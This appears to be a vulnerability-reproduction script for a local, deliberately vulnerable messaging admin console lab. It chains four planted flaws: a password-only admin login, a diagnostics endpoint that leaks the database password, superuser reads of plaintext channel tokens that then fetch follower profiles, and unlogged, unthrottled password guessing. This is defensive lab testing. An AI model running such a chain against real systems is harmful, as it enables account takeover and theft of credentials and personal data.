#!/usr/bin/env bash
# 脆弱構成（main）で、4つの構造上の穴がそのまま通ることを確かめる。
# 自分の手元（127.0.0.1）で起動したこのラボ以外には絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23300}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-msg-console-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# 認証情報は引数のJSONに直接書かず、Python で本文ファイルを作って渡す
login_req() { # $1=username $2=password $3=otp（空なら送らない） $4=出力ファイル → HTTPステータスを出力
  if [[ "$#" -ne 4 ]]; then echo "login_req: bad args" >&2; return 2; fi
  python3 - "$1" "$2" "$3" > "$TMP_DIR/login_body.json" <<'PY'
import json, sys
d = {"username": sys.argv[1], "password": sys.argv[2]}
if sys.argv[3]:
    d["otp"] = sys.argv[3]
print(json.dumps(d))
PY
  curl -s -o "$4" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' \
    --data-binary @"$TMP_DIR/login_body.json" "${BASE_URL}/admin/api/login"
}
json_field() { # $1=ファイル $2=キー
  python3 -c 'import json,sys; d=json.load(open(sys.argv[1], encoding="utf-8")); v=d.get(sys.argv[2]) if isinstance(d, dict) else None; print("" if v is None else v)' "$1" "$2"
}
auth_get() { # $1=セッション $2=パス $3=出力ファイル → HTTPステータス
  curl -s -o "$3" -w '%{http_code}' -m 5 -H "Authorization: Bearer $1" "${BASE_URL}$2"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-msg-console-lab" and d.get("db") is True else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Layer 1: leaked admin password alone opens the admin console (no second factor) ==="
code="$(login_req alpha_admin alpha-console-pass-2026 "" "$TMP_DIR/login1.json")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected password-only login to succeed (200) on vulnerable main, got ${code}" >&2
  exit 1
fi
SID="$(json_field "$TMP_DIR/login1.json" session)"
code="$(auth_get "$SID" /admin/api/me "$TMP_DIR/me1.json")"
if [[ "$code" != "200" || "$(json_field "$TMP_DIR/me1.json" username)" != "alpha_admin" ]]; then
  echo "FAIL: session from password-only login did not work (code=${code})" >&2
  exit 1
fi
echo "REPRODUCED Layer 1: alpha_admin logged in with password only (no one-time code)."

echo "=== [2] Layer 2: admin console diagnostics returns the server (DB) credential to a tenant admin ==="
code="$(auth_get "$SID" /admin/api/system/diagnostics "$TMP_DIR/diag.json")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected diagnostics to be reachable by tenant admin on vulnerable main, got ${code}" >&2
  exit 1
fi
LEAKED_DSN="$(python3 - "$TMP_DIR/diag.json" <<'PY'
import json, sys, urllib.parse
d = json.load(open(sys.argv[1], encoding="utf-8"))
dsn = ((d.get("config") or {}).get("database_url")) or ""
u = urllib.parse.urlparse(dsn)
if not (u.scheme.startswith("postgres") and u.username and u.password):
    sys.exit(1)
print(dsn)
PY
)" || { echo "FAIL: diagnostics did not include a DB connection string with a password" >&2; exit 1; }
echo "REPRODUCED Layer 2: diagnostics leaked a DB connection string with password (user=$(python3 -c 'import sys,urllib.parse; print(urllib.parse.urlparse(sys.argv[1]).username)' "$LEAKED_DSN"))."

echo "=== [3] Layer 3: the leaked DB credential reads plaintext channel credentials, which fetch follower profiles ==="
docker compose exec -T db psql -X -t -A -F '|' -d "$LEAKED_DSN" \
  -c "SELECT tenant_code, channel_token, channel_secret FROM channel_credentials ORDER BY tenant_code;" > "$TMP_DIR/creds.txt"
docker compose exec -T db psql -X -t -A -d "$LEAKED_DSN" \
  -c "SELECT (SELECT rolsuper FROM pg_roles WHERE rolname = current_user)::text || '|' || (SELECT count(*) FROM admin_users)::text || '|' || (SELECT count(*) FROM tenant_members)::text;" > "$TMP_DIR/extra.txt"
ALPHA_TOKEN="$(python3 - "$TMP_DIR/creds.txt" "$TMP_DIR/extra.txt" <<'PY'
import sys
rows = [l.split("|") for l in open(sys.argv[1], encoding="utf-8").read().splitlines() if l.strip()]
if [r[0] for r in rows] != ["alpha", "bravo"] or any(len(r) != 3 or not r[1] or not r[2] for r in rows):
    sys.exit(1)
extra = open(sys.argv[2], encoding="utf-8").read().strip().split("|")
if extra != ["true", "3", "3"]:
    sys.exit(2)
print(rows[0][1])
PY
)" || { echo "FAIL: expected leaked DSN (superuser) to read 2 plaintext channel credentials, 3 admin users and 3 members" >&2; exit 1; }

docker compose exec -T api python3 - "$ALPHA_TOKEN" > "$TMP_DIR/followers.json" <<'PY'
import sys, urllib.request
req = urllib.request.Request("http://platform:8090/v1/followers")
req.add_header("Authorization", f"Bearer {sys.argv[1]}")
with urllib.request.urlopen(req, timeout=5) as r:
    print(r.read().decode("utf-8"))
PY
python3 - "$TMP_DIR/followers.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
names = [f.get("display_name") for f in d.get("followers", [])]
if names != ["山田 太郎", "佐藤 花子", "伊藤 美咲"]:
    sys.exit(f"FAIL: unexpected follower profiles {names}")
keys = set().union(*(f.keys() for f in d["followers"]))
if not {"user_id", "display_name", "language"} <= keys or "渡辺 健太" in json.dumps(d, ensure_ascii=False):
    sys.exit(f"FAIL: unexpected follower fields {keys}")
print(f"REPRODUCED Layer 3: leaked DSN is SUPERUSER, read 2 plaintext channel credentials, and the alpha credential fetched {len(names)} follower profiles (blocked follower excluded).")
PY

echo "=== [4] Layer 4: repeated wrong passwords are neither recorded nor blocked ==="
pre_events="$(docker compose exec -T db psql -U postgres -d msg_console -t -A -c "SELECT count(*) FROM admin_auth_events;")"
for i in 1 2 3 4 5 6 7 8; do
  code="$(login_req bravo_admin "lab-wrong-guess-${i}" "" "$TMP_DIR/bad.json")"
  if [[ "$code" != "401" ]]; then
    echo "FAIL: expected wrong password attempt ${i} to be 401, got ${code}" >&2
    exit 1
  fi
done
OTP="$(python3 scripts/lab_totp.py bravo_admin)"
code="$(login_req bravo_admin bravo-console-pass-2026 "$OTP" "$TMP_DIR/login_b.json")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected bravo_admin login after 8 failures to still succeed on vulnerable main, got ${code}" >&2
  exit 1
fi
post_events="$(docker compose exec -T db psql -U postgres -d msg_console -t -A -c "SELECT count(*) FROM admin_auth_events;")"
if [[ "$post_events" != "$pre_events" ]]; then
  echo "FAIL: expected no new admin_auth_events on vulnerable main (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: 8 wrong passwords then a successful login, with 0 new admin_auth_events rows."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
